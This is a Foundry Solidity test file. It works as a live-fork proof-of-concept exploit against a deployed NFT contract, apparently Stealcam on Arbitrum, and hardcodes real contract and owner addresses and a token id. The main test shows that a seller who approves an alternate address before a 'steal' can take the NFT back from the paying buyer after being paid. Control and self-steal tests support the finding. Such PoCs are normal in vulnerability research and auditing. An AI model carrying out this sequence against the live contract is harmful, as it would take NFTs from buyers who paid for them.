// SPDX-License-Identifier: MIT
pragma solidity ^0.8.26;

import "forge-std/Test.sol";

interface IArbSys { function arbBlockNumber() external view returns (uint256); }

interface IStealcam {
    function owner() external view returns (address);
    function ownerOf(uint256 id) external view returns (address);
    function balanceOf(address o) external view returns (uint256);
    function getApproved(uint256 id) external view returns (address);
    function previousStealPrice(uint256 id) external view returns (uint256);
    function creator(uint256 id) external view returns (address);
    function approve(address spender, uint256 id) external;
    function transferFrom(address from, address to, uint256 id) external;
    function steal(uint256 id) external payable;
}

contract StealcamLiveForkTest is Test {
    address constant STEALCAM = 0x2F60c9Cee6450a8090E17a79E3dd2615a1c419EB;
    address constant OWNER = 0xb146a64D0650A195dBFf4aF35e0753A2400a4F83;
    address constant CREATOR = 0x91eD722E42D3BF37786cE3F583fa8F26caf7B213;
    uint256 constant TOKEN_ID = 19280;
    uint256 constant PREV_PRICE = 109181765377272086;

    IStealcam s;

    function setUp() public {
        s = IStealcam(STEALCAM);
        emit log_named_uint("forkBlock", block.number);
        assertEq(s.ownerOf(TOKEN_ID), OWNER, "live owner");
        assertEq(s.previousStealPrice(TOKEN_ID), PREV_PRICE, "live prev price");
        assertEq(s.creator(TOKEN_ID), CREATOR, "live creator");
        assertEq(s.getApproved(TOKEN_ID), address(0), "no pre-existing approval");
        assertEq(s.balanceOf(OWNER), 0, "live desynced balance");
    }

    function test_exploit_seller_reclaims_after_steal_live_fork() public {
        address alt = makeAddr("sellerAlt");
        address buyer = makeAddr("buyer");
        vm.deal(buyer, 1 ether);
        uint256 minSteal = PREV_PRICE * 110 / 100 + 0.001 ether;
        assertEq(minSteal, 121099941914999294);

        vm.prank(OWNER);
        s.approve(alt, TOKEN_ID);
        assertEq(s.getApproved(TOKEN_ID), alt);

        uint256 sellerBefore = OWNER.balance;
        uint256 creatorBefore = CREATOR.balance;
        uint256 protocolBefore = STEALCAM.balance;
        uint256 g0 = gasleft();
        vm.prank(buyer);
        s.steal{value: minSteal}(TOKEN_ID);
        uint256 g1 = gasleft();
        uint256 stealGas = g0 - g1;
        uint256 g2 = gasleft();
        vm.prank(alt);
        s.transferFrom(buyer, alt, TOKEN_ID);
        uint256 g3 = gasleft();
        uint256 tfGas = g2 - g3;

        uint256 surplus = minSteal - PREV_PRICE;
        uint256 creatorPay = surplus * 45 / 100;
        uint256 sellerPay = PREV_PRICE + creatorPay;
        uint256 protocolKeep = minSteal - sellerPay - creatorPay;
        assertEq(s.ownerOf(TOKEN_ID), alt);
        assertEq(s.getApproved(TOKEN_ID), address(0));
        assertEq(s.balanceOf(alt), 1);
        assertEq(s.balanceOf(buyer), type(uint256).max);
        assertEq(OWNER.balance, sellerBefore + sellerPay);
        assertEq(CREATOR.balance, creatorBefore + creatorPay);
        assertEq(STEALCAM.balance, protocolBefore + protocolKeep);
        emit log_named_uint("executionBlock", block.number);
        emit log_named_uint("forkL2Block", IArbSys(address(0x64)).arbBlockNumber());
        emit log_named_uint("chainid", block.chainid);
        emit log_named_uint("minStealWei", minSteal);
        emit log_named_uint("sellerPayWei", sellerPay);
        emit log_named_uint("creatorPayWei", creatorPay);
        emit log_named_uint("protocolKeepWei", protocolKeep);
        emit log_named_uint("stealGas", stealGas);
        emit log_named_uint("transferFromGas", tfGas);
    }

    function test_control_unapproved_seller_cannot_reclaim_live_fork() public {
        address buyer = makeAddr("buyer");
        vm.deal(buyer, 1 ether);
        uint256 minSteal = PREV_PRICE * 110 / 100 + 0.001 ether;
        vm.prank(buyer);
        s.steal{value: minSteal}(TOKEN_ID);
        vm.prank(OWNER);
        vm.expectRevert(bytes("NOT_AUTHORIZED"));
        s.transferFrom(buyer, OWNER, TOKEN_ID);
    }

    function test_self_steal_is_negative_ev_live_fork() public {
        // Attacker already owns token 19280 and plays both seller and buyer: no victim.
        address attacker = OWNER;
        uint256 minSteal = PREV_PRICE * 110 / 100 + 0.001 ether;
        vm.deal(attacker, 1 ether);
        uint256 beforeBal = attacker.balance;
        vm.prank(attacker);
        s.steal{value: minSteal}(TOKEN_ID);
        uint256 loss = beforeBal - attacker.balance;
        emit log_named_int("selfStealNetWei", -int256(loss));
        emit log_named_uint("selfStealLossWei", loss);
        emit log_named_uint("executionBlock", block.number);
        emit log_named_uint("forkL2Block", IArbSys(address(0x64)).arbBlockNumber());
        emit log_named_uint("chainid", block.chainid);
        assertLt(attacker.balance, beforeBal, "self steal must lose ETH");
        assertEq(s.ownerOf(TOKEN_ID), attacker);
    }
}
